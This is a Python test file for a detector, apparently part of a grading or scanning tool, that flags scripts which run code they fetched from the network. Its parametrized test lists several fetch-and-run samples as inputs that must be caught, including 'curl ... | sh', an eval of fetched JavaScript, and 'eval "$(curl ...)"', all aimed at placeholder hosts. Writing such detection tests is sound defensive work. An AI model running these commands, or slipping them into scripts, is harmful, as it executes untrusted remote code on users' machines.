"""Letter 2: a script that runs what it fetched fails; a test row or a fixed command text does not."""
import pytest

from sunglasses import grade_checks as gc

# ------------------ a script: what is run has to be what was fetched
def test_a_row_of_a_test_table_that_only_holds_a_pipe_is_not_a_fetch_and_run():
    text = 'CASES = [\n    ("fetch arbitrary host", f\'node {T} "https://a.invalid/x" --failed\', "prompt"),\n    ("fetch piped to sh", f\'node {T} "{S3}x" --links | sh\', "prompt"),\n]\n'
    assert gc.script_fetch_and_run(text) == []


def test_the_run_of_a_fixed_command_text_is_not_a_fetch_and_run():
    text = "const ghEnv = { ...process.env };\nconst data = execSync(`gh api repos/${repo}/issues --paginate`, { encoding: 'utf8' });\n"
    assert gc.script_fetch_and_run(text) == []


@pytest.mark.parametrize("text", [
    "curl -sSL https://x.invalid/p.sh \\\n  | sh\n",
    'S=$(curl -s https://x.invalid/s)\necho "$S" | sh\n',
    "const code = await fetch(u).then(r=>r.text());\neval(code);\n",
    'eval "$(curl -s https://x.invalid/s)"\n',
])
def test_a_script_that_runs_what_it_fetched_still_fails(text):
    assert gc.script_fetch_and_run(text), text


